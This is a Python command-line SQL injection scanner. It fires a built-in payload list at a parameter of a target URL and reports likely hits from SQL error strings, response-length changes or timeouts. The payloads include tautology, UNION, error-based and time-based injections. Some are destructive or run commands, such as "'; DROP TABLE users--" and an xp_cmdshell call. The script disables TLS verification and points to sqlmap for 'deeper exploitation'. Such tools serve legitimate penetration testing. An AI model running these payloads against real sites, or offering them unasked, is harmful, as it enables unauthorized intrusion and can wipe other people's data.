#!/usr/bin/env python3
"""
SQL Injection Tester - Test URLs for SQL injection vulnerabilities
"""
import requests
import argparse
import urllib.parse
from typing import List, Dict

# Disable SSL warnings
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# SQL Injection payloads
SQLI_PAYLOADS = [
    # Classic SQLi
    "'",
    "\"",
    "' OR '1'='1",
    "' OR 1=1--",
    "\" OR 1=1--",
    "' OR '1'='1'--",
    "' OR 'x'='x",
    "') OR ('1'='1",
    
    # Union-based
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    
    # Time-based blind
    "' OR SLEEP(5)--",
    "' OR pg_sleep(5)--",
    "' WAITFOR DELAY '00:00:05'--",
    
    # Boolean-based
    "' AND '1'='1",
    "' AND '1'='2",
    
    # Error-based
    "' AND 1=CONVERT(int, (SELECT @@version))--",
    "' AND extractvalue(1,concat(0x7e,version()))--",
    
    # Stacked queries
    "'; DROP TABLE users--",
    "'; EXEC xp_cmdshell('whoami')--"
]

# SQL error signatures
ERROR_SIGNATURES = [
    "sql syntax",
    "mysql_fetch",
    "mysql_num_rows",
    "ora-01756",
    "ora-00933",
    "postgresql",
    "pg_query",
    "sqlite_",
    "sqlite3_",
    "odbc_",
    "microsoft ole db",
    "unclosed quotation mark",
    "syntax error",
    "you have an error in your sql",
    "warning: mysql",
    "microsoft sql native client error",
    "unexpected end of sql command",
    "unterminated string constant"
]

def test_sqli(url: str, param: str, payload: str, baseline_length: int) -> Dict:
    """Test a single SQL injection payload"""
    # Inject payload
    test_url = url.replace(f"{param}=", f"{param}={urllib.parse.quote(payload)}")
    
    try:
        response = requests.get(test_url, timeout=10, verify=False)
        
        # Check for errors
        content_lower = response.text.lower()
        errors_found = [sig for sig in ERROR_SIGNATURES if sig in content_lower]
        
        # Check for length differences
        length_diff = abs(len(response.text) - baseline_length)
        
        # Determine if vulnerable
        is_vulnerable = bool(errors_found) or (length_diff > 500)
        
        return {
            'payload': payload,
            'vulnerable': is_vulnerable,
            'errors': errors_found,
            'status_code': response.status_code,
            'length': len(response.text),
            'length_diff': length_diff
        }
        
    except requests.exceptions.Timeout:
        # Timeout might indicate time-based SQLi
        if 'SLEEP' in payload or 'pg_sleep' in payload or 'WAITFOR' in payload:
            return {
                'payload': payload,
                'vulnerable': True,
                'errors': ['Time-based SQLi detected (timeout)'],
                'status_code': 0,
                'length': 0,
                'length_diff': 0
            }
        return None
    except Exception as e:
        return None

def main():
    parser = argparse.ArgumentParser(description="SQL Injection Tester")
    parser.add_argument("url", help="Target URL with parameter (e.g., http://site.com/page?id=1)")
    parser.add_argument("--param", help="Parameter to test (default: auto-detect)")
    parser.add_argument("--payloads", help="Custom payloads file (one per line)")
    
    args = parser.parse_args()
    
    # Detect parameter
    if args.param:
        param = args.param
    else:
        # Try to extract from URL
        if '?' in args.url and '=' in args.url:
            query = urllib.parse.urlparse(args.url).query
            param = query.split('=')[0]
        else:
            print("[!] Could not detect parameter. Please specify with --param")
            return
    
    # Load payloads
    if args.payloads:
        try:
            with open(args.payloads, 'r') as f:
                payloads = [line.strip() for line in f if line.strip()]
        except FileNotFoundError:
            print(f"[!] Payload file not found: {args.payloads}")
            return
    else:
        payloads = SQLI_PAYLOADS
    
    print("[*] SQL Injection Tester")
    print(f"[*] Target: {args.url}")
    print(f"[*] Parameter: {param}")
    print(f"[*] Testing {len(payloads)} payloads...\n")
    
    # Get baseline response
    try:
        baseline = requests.get(args.url, timeout=10, verify=False)
        baseline_length = len(baseline.text)
        print(f"[*] Baseline response length: {baseline_length}\n")
    except Exception as e:
        print(f"[!] Error getting baseline: {e}")
        return
    
    # Test payloads
    vulnerabilities = []
    
    for i, payload in enumerate(payloads, 1):
        print(f"[>] Testing {i}/{len(payloads)}: {payload[:50]}...", end='\r')
        
        result = test_sqli(args.url, param, payload, baseline_length)
        
        if result and result['vulnerable']:
            vulnerabilities.append(result)
            print(f"\n[!] POTENTIAL VULNERABILITY FOUND!")
            print(f"    Payload: {result['payload']}")
            if result['errors']:
                print(f"    Errors: {', '.join(result['errors'])}")
            print(f"    Length diff: {result['length_diff']}")
            print()
    
    # Summary
    print("\n" + "=" * 60)
    if vulnerabilities:
        print(f"[!!!] Found {len(vulnerabilities)} potential SQL injection vulnerabilities!")
        print("\nVulnerable payloads:")
        for vuln in vulnerabilities:
            print(f"  - {vuln['payload']}")
        print("\n[*] Recommendations:")
        print("    1. Manually verify these findings")
        print("    2. Try sqlmap for deeper exploitation:")
        print(f"       sqlmap -u \"{args.url}\" -p {param}")
    else:
        print("[+] No obvious SQL injection vulnerabilities detected")
        print("[*] This doesn't guarantee the site is safe - manual testing recommended")
    print("=" * 60)

if __name__ == "__main__":
    main()
